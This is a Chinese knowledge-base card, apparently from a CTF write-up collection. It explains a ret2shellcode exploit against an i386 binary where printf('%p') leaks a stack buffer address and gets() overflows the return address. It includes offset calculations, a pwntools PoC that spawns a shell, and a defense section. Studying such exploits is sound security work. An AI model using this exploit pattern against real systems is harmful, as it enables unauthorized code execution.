---
id: binary-pwn-stack-printf-p-leak-stack-buffer-ret2shellcode
title: printf("%p") 泄露栈缓冲地址 + NX 关闭的 i386 程序 ret2shellcode：gets 溢出返回地址填 泄露地址+0x12A+8，紧跟 shellcode 直接执行
type: scenario
domain: binary
path: binary/pwn/stack
technique: printf-p-leak-stack-buffer-addr-ret2shellcode
tags:
- pwn
- stack-overflow
- ret2shellcode
- stack-leak
- printf
- nx-disabled
- pie
- i386
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1354
  verified_at: '2026-12-17T09:31:33+08:00'
  notes: 已对照原文全文与 13 张图片核对：checksec 图（i386-32-little、Full RELRO、No canary、NX disabled、PIE enabled、RWX Has RWX segments）；main 调 echo(&argc)；echo 中 s [ebp-12Ah]、printf("Take this, you might need it on your journey %p!\n",&s) 泄露栈地址后 gets(&s)；原文 exp a*(0x12a+4)+p32(ret+0x12a+0x8)+asm(shellcraft.sh()) 与卡内一致。无 CVE、无受影响版本；无 sources/source_url。
url: /docs/binary/pwn/stack/binary-pwn-stack-printf-p-leak-stack-buffer-ret2shellcode/
draft: false
kb_aliases:
- '%p 泄露栈地址 ret2shellcode'
- 泄露 &s 后 shellcode
- echo 函数泄露栈地址
- ret2sc 栈地址泄露
- NX 关闭 shellcode
- 泄露栈缓冲地址覆盖返回
---

## 一句话结论

i386 PIE 程序（NX disabled、Has RWX segments、Full RELRO、无 canary）的 `echo()` 先 `printf("Take this, you might need it on your journey %p!\n", &s)` 把栈缓冲 `s` 的地址打印给用户，再 `gets(&s)`；`s` 在 `[ebp-0x12Ah]`，溢出 payload `"a"*(0x12A+4) + p32(leaked + 0x12A + 8) + shellcode` 把返回地址覆盖为 `&s + 0x12A + 8`（即紧接在返回地址之后的 shellcode 起始地址），函数返回直接执行 shellcode。

## 原理

- **泄露**：echo 函数里 `char s; // [esp+Eh] [ebp-12Ah]`，`printf("Take this, you might need it on your journey %p!\n", &s); return gets(&s);`——把栈缓冲 s 的运行时地址以 %p 打印。PIE 与 ASLR 下代码/栈地址不可预测，但有此泄露就能算出 shellcode 在栈上的位置。
- **溢出**：gets(&s) 无长度限制；s 到保存的 ebp 距离 0x12A，再 4 字节覆盖返回地址：`"a"*(0x12A+4)` 填满 s→ebp（0x12A）+ 覆盖 saved ebp（4 字节），接着 p32() 覆盖 ret。
- **计算目标**：返回地址槽位于 `&s + 0x12A + 4`，其后的第一个字节 `&s + 0x12A + 8` 就是 payload 里紧跟 p32 的 shellcode 起点；把 ret 填成该地址即可。
- **为什么成立**：NX 关闭（checksec: NX disabled，RWX: Has RWX segments）→ 栈页可执行；PIE 只影响代码地址，不影响栈上 shellcode 的地址计算（靠 %p 泄露）。
- **保护**：i386-32-little；RELRO: Full RELRO；No canary found；NX disabled；PIE enabled。

## 触发条件

- 程序向用户泄露栈缓冲地址（printf %p），且随后存在不限长输入覆盖返回地址；
- NX 关闭（栈可执行）；
- 溢出偏移可确定（0x12A + saved ebp）。

## 利用步骤

1. checksec：i386、NX disabled、PIE；IDA 看 echo()：printf %p 泄露 `&s`，随后 gets(&s)；s 在 ebp-0x12A。
2. recvuntil 读到 "Take this, you might need it on your journey "，解析 `%p` 得到 ret（&s）。
3. 构造 payload：`b"a"*(0x12a+4) + p32(ret + 0x12a + 8) + asm(shellcraft.sh())`。
4. 发送，echo 返回后跳到 shellcode，getshell。

## PoC

```python
from pwn import *
context(arch='i386', os='linux')
p = remote(host, port)        # 或 process('./pwn3')
p.recvuntil("Take this, you might need it on your journey ")
ret = int(p.recv()[:10], 16)  # %p 泄露的 &s（取前 10 字符）
p.sendline(b"a"*(0x12a+4) + p32(ret + 0x12a + 8) + asm(shellcraft.sh()))
p.interactive()
```

## 变体与关联

- 同样“%p 泄露栈地址 + shellcode”的不同载体：[[binary-pwn-stack-http-uri-unescape-overflow-stack-leak-shellcode]]（HTTP URI 解码溢出）、[[binary-pwn-stack-short-overflow-pivot-stack-printf-bufaddr-secret-leak-ret2libc]]（短溢出 + printf 泄栈地址，ret2libc 路线）。
- 需先改开关变量才泄露的变体见 [[binary-pwn-stack-menu-magic-var-leak-ret2shellcode]]。
- 若 NX 开启则需改走 mprotect/ROP（见 [[binary-pwn-rop-mprotect-bss-rwx-read-shellcode]]）。

## 检测与防御

- 去掉 `%p` 泄露栈地址；gets 改 fgets；开 NX/Canary/PIE 全开。
- 检测：输出含栈地址的格式化串、输入长度超过缓冲的请求。
- 加固：栈可执行（execstack）应禁止。
